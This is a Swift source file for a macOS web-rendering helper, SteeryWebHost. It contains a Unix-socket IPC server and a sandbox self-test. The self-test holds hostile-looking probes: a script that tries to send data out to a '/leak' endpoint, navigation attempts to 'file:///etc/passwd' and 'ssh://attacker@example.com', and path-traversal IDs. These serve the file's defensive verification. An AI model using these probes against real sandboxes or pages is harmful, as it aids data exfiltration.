#if os(macOS)
import AppKit
import Darwin
import Foundation
import SteeryGuardBridge
import SteeryWebHost

struct WebHostSelfVerifyReport: Codable {
    var contentRulesCompiled: Bool
    var lockdownRtcUndefined: Bool
    var blackholeHits: Int
    var tilePngRendered: Bool
    var tileByteSize: Int
    var tileReadOnlyFDWriteDenied: Bool
    var hoverHitLabel: String?
    var hoverNonFiniteRejected: Bool
    var invalidSurfaceIDsRejected: Bool
    var nonAirlockSchemesBlocked: Bool
    var blockedNavigationCount: Int
    var standaloneWindowHasDelegates: Bool
    var closedBridgeRejectsUnknown: Bool
    var blackholeNilPortRejected: Bool
    var unboundStopPreservesForeignPathOK: Bool
    var liveSocketIpcDispatchOK: Bool
    var verdict: String
}

/// Live `AF_UNIX` IPC server inside keyless `SteeryWebHost.app` dispatching `web.surface_render`
/// (returning Retina PNG tiles via `SCM_RIGHTS` RO FDs), `web.surface_hover`, `web.window_open`,
/// `web.window_close`, `sys.ping`, and `sys.shutdown`.
@MainActor
final class WebHostIpcServer {
    let socketPath: String
    private let surface: UnifiedPictureTileSurface
    private var listenFD: Int32 = -1
    private var boundSocketIdentity: (dev: dev_t, ino: ino_t)?
    private var running = false

    init(socketPath: String, surface: UnifiedPictureTileSurface) {
        self.socketPath = socketPath
        self.surface = surface
    }

    func start() throws {
        let fd = try GuardIpcTransport.bindUnixSocket(path: socketPath, backlog: 16)
        self.listenFD = fd
        var st = stat()
        if socketPath.withCString({ Darwin.lstat($0, &st) }) == 0,
           (st.st_mode & S_IFMT) == S_IFSOCK {
            self.boundSocketIdentity = (dev: st.st_dev, ino: st.st_ino)
        } else {
            self.boundSocketIdentity = nil
        }
        self.running = true

        let acceptThread = Thread { [weak self] in
            self?.runAcceptLoop(listenFD: fd)
        }
        acceptThread.name = "dev.steery.webhost.accept"
        acceptThread.qualityOfService = .userInitiated
        acceptThread.start()
    }

    func stop() {
        running = false
        if listenFD >= 0 {
            _ = Darwin.shutdown(listenFD, SHUT_RDWR)
            Darwin.close(listenFD)
            listenFD = -1
            let identity = boundSocketIdentity
            boundSocketIdentity = nil
            GuardIpcTransport.safeUnlinkOwnedSocket(
                path: socketPath,
                expectedDev: identity?.dev,
                expectedIno: identity?.ino
            )
        }
    }

    private nonisolated func runAcceptLoop(listenFD: Int32) {
        while true {
            let clientFD = Darwin.accept(listenFD, nil, nil)
            if clientFD < 0 {
                if errno == EINTR { continue }
                return
            }
            _ = Darwin.fcntl(clientFD, F_SETFD, FD_CLOEXEC)
            let peerThread = Thread { [weak self] in
                self?.serveClient(fd: clientFD)
            }
            peerThread.name = "dev.steery.webhost.peer.\(clientFD)"
            peerThread.qualityOfService = .userInitiated
            peerThread.start()
        }
    }

    private nonisolated func serveClient(fd: Int32) {
        defer { Darwin.close(fd) }
        guard let peerUID = try? GuardIpcTransport.peerEffectiveUID(of: fd),
              (try? GuardIpcTransport.validatePeerUID(peerUID)) != nil else {
            return
        }
        let writeLock = NSLock()
        while true {
            let req: GuardWireEnvelope
            let attachedFD: Int32?
            do {
                (req, attachedFD) = try GuardIpcTransport.recvEnvelope(fd: fd)
            } catch {
                return
            }
            if let attachedFD { Darwin.close(attachedFD) }
            if req.kind != .req { continue }

            let sem = DispatchSemaphore(value: 0)
            let box = WebDispatchResultBox()
            Task { @MainActor [weak self] in
                defer { sem.signal() }
                guard let self else { return }
                let (reply, outFD, stopServer) = await self.dispatch(req)
                box.set(reply: reply, outFD: outFD, stop: stopServer)
            }
            sem.wait()

            let (responseTuple, shouldExit) = box.take()
            if let (reply, outFD) = responseTuple {
                _ = writeLock.withLock {
                    try? GuardIpcTransport.sendEnvelope(fd: fd, envelope: reply, attachFD: outFD)
                }
                if let outFD { Darwin.close(outFD) }
            }
            if shouldExit { return }
        }
    }

    private func dispatch(_ req: GuardWireEnvelope) async -> (GuardWireEnvelope, Int32?, Bool) {
        guard let op = GuardIpcOp(rawValue: req.op) else {
            return (
                GuardWireEnvelope.error(
                    id: req.id,
                    op: req.op,
                    code: .policyDenied,
                    message: "disallowed op on SteeryWebHost"
                ),
                nil,
                false
            )
        }

        switch op {
        case .sysPing:
            return (
                GuardWireEnvelope(id: req.id, kind: .res, op: .sysPing, body: req.body),
                nil,
                false
            )

        case .sysShutdown:
            return (
                GuardWireEnvelope(id: req.id, kind: .res, op: .sysShutdown, body: ["ok": .bool(true)]),
                nil,
                true
            )

        case .webSurfaceRender:
            let surfaceID = req.body["surface_id"]?.stringValue ?? UUID().uuidString.lowercased()
            let html = req.body["html"]?.stringValue ?? "<!doctype html><html><body></body></html>"
            let width = max(1, Int(req.body["width"]?.intValue ?? 320))
            let height = max(1, Int(req.body["height"]?.intValue ?? 200))
            let scale = req.body["scale"]?.doubleValue ?? 2.0
            do {
                let tile = try await surface.renderTileToReadOnlyFD(
                    surfaceID: surfaceID,
                    html: html,
                    widthPx: width,
                    heightPx: height,
                    scale: scale
                )
                let reply = GuardWireEnvelope(
                    id: req.id,
                    kind: .res,
                    op: .webSurfaceRender,
                    body: [
                        "surface_id": .string(tile.metadata.surfaceID),
                        "width_px": .integer(Int64(tile.metadata.widthPx)),
                        "height_px": .integer(Int64(tile.metadata.heightPx)),
                        "byte_size": .integer(Int64(tile.metadata.byteSize)),
                        "sha256": .string(tile.metadata.sha256Hex),
                        "mime": .string(tile.metadata.mime),
                    ]
                )
                return (reply, tile.readOnlyFD, false)
            } catch {
                return (
                    GuardWireEnvelope.error(
                        id: req.id,
                        op: req.op,
                        code: .upstream,
                        message: "render failed: \(error.localizedDescription)"
                    ),
                    nil,
                    false
                )
            }

        case .webSurfaceHover:
            let surfaceID = req.body["surface_id"]?.stringValue ?? ""
            let x = req.body["x"]?.doubleValue ?? 0
            let y = req.body["y"]?.doubleValue ?? 0
            let hover = await surface.queryHover(surfaceID: surfaceID, x: x, y: y)
            var body: [String: GuardJSONValue] = ["hit": .bool(hover.hit)]
            if let label = hover.label { body["label"] = .string(label) }
            if let detail = hover.detail { body["detail"] = .string(detail) }
            if let itemID = hover.itemID { body["item_id"] = .string(itemID) }
            return (
                GuardWireEnvelope(id: req.id, kind: .res, op: .webSurfaceHover, body: body),
                nil,
                false
            )

        case .webWindowOpen:
            let windowID = req.body["window_id"]?.stringValue
                ?? req.body["target"]?.stringValue
                ?? UUID().uuidString.lowercased()
            let title = req.body["title"]?.stringValue ?? "Steery"
            let html = req.body["html"]?.stringValue ?? "<!doctype html><html><body></body></html>"
            do {
                try surface.openStandaloneWindow(windowID: windowID, title: title, html: html)
                return (
                    GuardWireEnvelope(
                        id: req.id,
                        kind: .res,
                        op: .webWindowOpen,
                        body: ["window_id": .string(windowID), "opened": .bool(true)]
                    ),
                    nil,
                    false
                )
            } catch {
                return (
                    GuardWireEnvelope.error(
                        id: req.id,
                        op: req.op,
                        code: .schemaViolation,
                        message: "invalid window_id or airlock error: \(error.localizedDescription)"
                    ),
                    nil,
                    false
                )
            }

        case .webWindowClose:
            let windowID = req.body["window_id"]?.stringValue ?? ""
            surface.closeStandaloneWindow(windowID: windowID)
            return (
                GuardWireEnvelope(
                    id: req.id,
                    kind: .res,
                    op: .webWindowClose,
                    body: ["window_id": .string(windowID), "closed": .bool(true)]
                ),
                nil,
                false
            )

        default:
            return (
                GuardWireEnvelope.error(
                    id: req.id,
                    op: req.op,
                    code: .policyDenied,
                    message: "op `\(req.op)` is not permitted on keyless SteeryWebHost"
                ),
                nil,
                false
            )
        }
    }
}

@MainActor
final class WebHostDaemonDelegate: NSObject, NSApplicationDelegate {
    private let socketPath: String
    private var airlock: LockdownWebAirlock?
    private var server: WebHostIpcServer?

    init(socketPath: String) {
        self.socketPath = socketPath
    }

    func applicationDidFinishLaunching(_ notification: Notification) {
        Task { @MainActor in
            do {
                let airlock = try await LockdownWebAirlock.createFailClosed()
                let surface = UnifiedPictureTileSurface(airlock: airlock)
                let server = WebHostIpcServer(socketPath: socketPath, surface: surface)
                try server.start()
                self.airlock = airlock
                self.server = server
                fputs("SteeryWebHost accepting IPC connections on \(socketPath)\n", stderr)
            } catch {
                fputs("SteeryWebHost startup failed: \(error)\n", stderr)
                exit(1)
            }
        }
    }

    func applicationWillTerminate(_ notification: Notification) {
        server?.stop()
        airlock?.blackhole.stop()
    }
}

@MainActor
final class WebHostSelfVerifyDelegate: NSObject, NSApplicationDelegate {
    func applicationDidFinishLaunching(_ notification: Notification) {
        Task { @MainActor in
            await self.runVerification()
        }
    }

    func runVerification() async {
        do {
            let airlock = try await LockdownWebAirlock.createFailClosed()
            let surface = UnifiedPictureTileSurface(airlock: airlock)

            let html = """
            <!doctype html>
            <html>
            <body style="margin:0;background:#0d1117;color:#e6edf3;font-family:-apple-system;">
              <div id="bar" data-hover-label="Revenue Q4" data-hover-detail="$420k" data-item-id="bar-q4"
                   style="position:absolute;left:20px;top:20px;width:200px;height:80px;background:#2f81f7;">
                Unified Chart Tile
              </div>
              <script>
                window.__rtcType = typeof RTCPeerConnection;
                try { fetch('https://1.1.1.1/leak').catch(function(){}); } catch(e) {}
                try { new WebSocket('wss://1.1.1.1/leak'); } catch(e) {}
              </script>
            </body>
            </html>
            """

            let tile = try await surface.renderTileToReadOnlyFD(
                surfaceID: "verify-chart-1",
                html: html,
                widthPx: 320,
                heightPx: 140
            )
            let writeDenied = "x".withCString { Darwin.write(tile.readOnlyFD, $0, 1) } < 0
            let bytes = try GuardIpcTransport.readAllAndClose(fd: tile.readOnlyFD)
            let pngMagic = bytes.count >= 8 && bytes.prefix(4) == Data([0x89, 0x50, 0x4E, 0x47])

            let rtcType = await surface.evaluateJSString(surfaceID: "verify-chart-1", script: "window.__rtcType")
            let hover = await surface.queryHover(surfaceID: "verify-chart-1", x: 60, y: 50)
            let hoverNaN = await surface.queryHover(surfaceID: "verify-chart-1", x: .nan, y: 50)
            let hoverInf = await surface.queryHover(surfaceID: "verify-chart-1", x: 60, y: .infinity)
            let hoverNonFiniteRejected = !hoverNaN.hit && !hoverInf.hit

            // Verify invalid surfaceIDs / windowIDs are rejected (no URL authority injection or force-unwrap).
            let badIDs = ["", "../evil", "a@b", "foo/bar", "bad:80", "-leading", "trailing-"]
            var invalidSurfaceIDsRejected = true
            for badID in badIDs {
                if (try? LockdownWebAirlock.validateSurfaceID(badID)) != nil {
                    invalidSurfaceIDsRejected = false
                }
                if (try? surface.openStandaloneWindow(windowID: badID, title: "Bad", html: html, orderFront: false)) != nil {
                    invalidSurfaceIDsRejected = false
                }
            }

            // Verify live navigation blocking of non-airlock schemes on offscreen WebView.
            let escapeTargets = [
                "file:///etc/passwd",
                "ssh://attacker@example.com",
                "mailto:leak@example.com",
                "steery://open/evil",
                "x-apple.systempreferences:com.apple.preference.security",
                "steery-guard-web://other-surface/index.html",
            ]
            for target in escapeTargets {
                _ = await surface.evaluateJSString(
                    surfaceID: "verify-chart-1",
                    script: "window.location.href = '\(target)'; 'triggered';"
                )
                try? await Task.sleep(for: .milliseconds(30))
            }
            _ = await surface.evaluateJSString(
                surfaceID: "verify-chart-1",
                script: "window.open('steery://open/popup', '_blank'); 'popup';"
            )
            try? await Task.sleep(for: .milliseconds(40))

            let offscreenDelegate = surface.offscreenAirlockDelegate(surfaceID: "verify-chart-1")
            let currentHref = await surface.evaluateJSString(surfaceID: "verify-chart-1", script: "window.location.href")
            let delegateBlocksAllEscapeSchemes = offscreenDelegate.map { del in
                escapeTargets.allSatisfy { !del.isAllowedAirlockURL(URL(string: $0)) }
                    && del.isAllowedAirlockURL(URL(string: "steery-guard-web://verify-chart-1/index.html"))
            } ?? false
            let blockedNavCount = offscreenDelegate?.blockedNavigationCount ?? 0
            let nonAirlockSchemesBlocked = delegateBlocksAllEscapeSchemes
                && surface.offscreenHasAirlockDelegates(surfaceID: "verify-chart-1")
                && blockedNavCount >= 1
                && currentHref == "steery-guard-web://verify-chart-1/index.html"

            // Verify standalone window also installs and retains fail-closed WKNavigationDelegate + WKUIDelegate.
            try surface.openStandaloneWindow(
                windowID: "verify-standalone-1",
                title: "Verify Standalone",
                html: html,
                width: 320,
                height: 200,
                orderFront: false
            )
            let standaloneDelegate = surface.standaloneAirlockDelegate(windowID: "verify-standalone-1")
            let standaloneWindowHasDelegates = standaloneDelegate != nil
                && surface.standaloneHasAirlockDelegates(windowID: "verify-standalone-1")
                && (standaloneDelegate?.isAllowedAirlockURL(URL(string: "steery-guard-web://verify-standalone-1/index.html")) == true)
                && (standaloneDelegate?.isAllowedAirlockURL(URL(string: "file:///etc/passwd")) == false)
                && (standaloneDelegate?.isAllowedAirlockURL(URL(string: "steery://open/evil")) == false)
            surface.closeStandaloneWindow(windowID: "verify-standalone-1")

            let badRejected: Bool
            do {
                _ = try GuardBridgeMessageValidator.parseClosedMessage(["kind": "eval_shell", "surface_id": "x"])
                badRejected = false
            } catch {
                badRejected = true
            }
            let originEnforced = GuardBridgeMessageValidator.isAllowedMessageOrigin(
                isMainFrame: true,
                frameURL: URL(string: "steery-guard-web://verify-chart-1/index.html"),
                expectedSurfaceID: "verify-chart-1",
                messageSurfaceID: "verify-chart-1"
            ) && !GuardBridgeMessageValidator.isAllowedMessageOrigin(
                isMainFrame: false,
                frameURL: URL(string: "steery-guard-web://verify-chart-1/index.html"),
                expectedSurfaceID: "verify-chart-1",
                messageSurfaceID: "verify-chart-1"
            ) && !GuardBridgeMessageValidator.isAllowedMessageOrigin(
                isMainFrame: true,
                frameURL: URL(string: "https://evil.example/index.html"),
                expectedSurfaceID: "verify-chart-1",
                messageSurfaceID: "verify-chart-1"
            ) && !GuardBridgeMessageValidator.isAllowedMessageOrigin(
                isMainFrame: true,
                frameURL: URL(string: "steery-guard-web://other-surface/index.html"),
                expectedSurfaceID: "verify-chart-1",
                messageSurfaceID: "verify-chart-1"
            )

            // Verify nil/zero SOCKSv5 blackhole port fails closed instead of skipping proxy installation.
            let blackholeNilPortRejected: Bool
            do {
                _ = try LockdownWebAirlock.makeBlackholeProxyConfiguration(port: 0)
                blackholeNilPortRejected = false
            } catch WebAirlockError.invalidBlackholePort(0) {
                blackholeNilPortRejected = true
            } catch {
                blackholeNilPortRejected = false
            }

            // Also verify live socket accept() + web.surface_render (SCM_RIGHTS RO FD) + web.surface_hover IPC dispatch.
            let baseTmp = NSTemporaryDirectory().trimmingCharacters(in: CharacterSet(charactersIn: "/"))
            var dirTmpl = Array("/\(baseTmp)/steery-webhost-verify-XXXXXX".utf8CString)
            let dirOK = dirTmpl.withUnsafeMutableBufferPointer { buf -> Bool in
                guard let p = buf.baseAddress else { return false }
                return Darwin.mkdtemp(p) != nil
            }
            let verifySockDir = dirOK
                ? (dirTmpl.withUnsafeBufferPointer { ptr in ptr.baseAddress.map { String(cString: $0) } ?? "" })
                : ""
            let verifySock = "\(verifySockDir)/webhost.sock"
            var ipcDispatchOK = false
            var unboundStopPreservesForeignPathOK = false
            if !verifySockDir.isEmpty {
                let regularFilePath = "\(verifySockDir)/not-a-socket.txt"
                FileManager.default.createFile(atPath: regularFilePath, contents: Data("keep".utf8))
                let unboundServer = WebHostIpcServer(socketPath: regularFilePath, surface: surface)
                let bindRejected = (try? unboundServer.start()) == nil
                unboundServer.stop()
                unboundStopPreservesForeignPathOK = bindRejected
                    && FileManager.default.fileExists(atPath: regularFilePath)
                try? FileManager.default.removeItem(atPath: regularFilePath)

                let server = WebHostIpcServer(socketPath: verifySock, surface: surface)
                defer {
                    server.stop()
                    try? FileManager.default.removeItem(atPath: verifySockDir)
                }
                do {
                    try server.start()
                    let clientFD = try GuardIpcTransport.connectUnixSocket(path: verifySock)
                    let client = GuardIpcClient(fd: clientFD, ownsFD: true)
                    defer { client.close() }

                    let renderReply = try await client.request(op: .webSurfaceRender, body: [
                        "surface_id": .string("ipc-chart-1"),
                        "html": .string(html),
                        "width": .integer(320),
                        "height": .integer(140),
                        "scale": .number(2.0),
                    ])
                    let hoverReply = try await client.request(op: .webSurfaceHover, body: [
                        "surface_id": .string("ipc-chart-1"),
                        "x": .number(60),
                        "y": .number(50),
                    ])
                    if let rfd = renderReply.attachedFD {
                        let ipcBytes = try GuardIpcTransport.readAllAndClose(fd: rfd)
                        ipcDispatchOK = ipcBytes.prefix(4) == Data([0x89, 0x50, 0x4E, 0x47])
                            && hoverReply.envelope.body["label"]?.stringValue == "Revenue Q4"
                    }
                } catch {
                    ipcDispatchOK = false
                }
            }

            let hits = airlock.blackhole.hitCount
            let rtcOK = rtcType == "undefined"
            let allOK = rtcOK && hits == 0 && pngMagic && writeDenied && hover.label == "Revenue Q4"
                && hoverNonFiniteRejected && invalidSurfaceIDsRejected
                && nonAirlockSchemesBlocked && standaloneWindowHasDelegates
                && badRejected && originEnforced && blackholeNilPortRejected
                && unboundStopPreservesForeignPathOK && ipcDispatchOK

            let report = WebHostSelfVerifyReport(
                contentRulesCompiled: true,
                lockdownRtcUndefined: rtcOK,
                blackholeHits: hits,
                tilePngRendered: pngMagic,
                tileByteSize: bytes.count,
                tileReadOnlyFDWriteDenied: writeDenied,
                hoverHitLabel: hover.label,
                hoverNonFiniteRejected: hoverNonFiniteRejected,
                invalidSurfaceIDsRejected: invalidSurfaceIDsRejected,
                nonAirlockSchemesBlocked: nonAirlockSchemesBlocked,
                blockedNavigationCount: blockedNavCount,
                standaloneWindowHasDelegates: standaloneWindowHasDelegates,
                closedBridgeRejectsUnknown: badRejected,
                blackholeNilPortRejected: blackholeNilPortRejected,
                unboundStopPreservesForeignPathOK: unboundStopPreservesForeignPathOK,
                liveSocketIpcDispatchOK: ipcDispatchOK,
                verdict: allOK ? "VERIFIED" : "FAILED"
            )
            let enc = JSONEncoder()
            enc.outputFormatting = [.prettyPrinted, .sortedKeys]
            if let data = try? enc.encode(report), let text = String(data: data, encoding: .utf8) {
                print(text)
            }
            airlock.blackhole.stop()
            exit(allOK ? 0 : 1)
        } catch {
            fputs("SteeryWebHost self-verify failed: \(error)\n", stderr)
            exit(1)
        }
    }
}

@main
struct SteeryWebHostMain {
    static func main() {
        let args = CommandLine.arguments
        let selfVerify = args.contains("--self-verify")
        let socketPath: String
        if let idx = args.firstIndex(of: "--socket"), args.indices.contains(idx + 1) {
            socketPath = args[idx + 1]
        } else {
            let home = FileManager.default.homeDirectoryForCurrentUser.path
            socketPath = "\(home)/.config/steery/run/webhost.sock"
        }

        MainActor.assumeIsolated {
            let app = NSApplication.shared
            app.setActivationPolicy(.accessory)
            if selfVerify {
                let delegate = WebHostSelfVerifyDelegate()
                app.delegate = delegate
                app.run()
            } else {
                let delegate = WebHostDaemonDelegate(socketPath: socketPath)
                app.delegate = delegate
                app.run()
            }
        }
    }
}

private final class WebDispatchResultBox: @unchecked Sendable {
    private let lock = NSLock()
    private var response: (GuardWireEnvelope, Int32?)?
    private var stop = false

    func set(reply: GuardWireEnvelope, outFD: Int32?, stop: Bool) {
        lock.withLock {
            self.response = (reply, outFD)
            self.stop = stop
        }
    }

    func take() -> ((GuardWireEnvelope, Int32?)?, Bool) {
        lock.withLock { (response, stop) }
    }
}
#endif
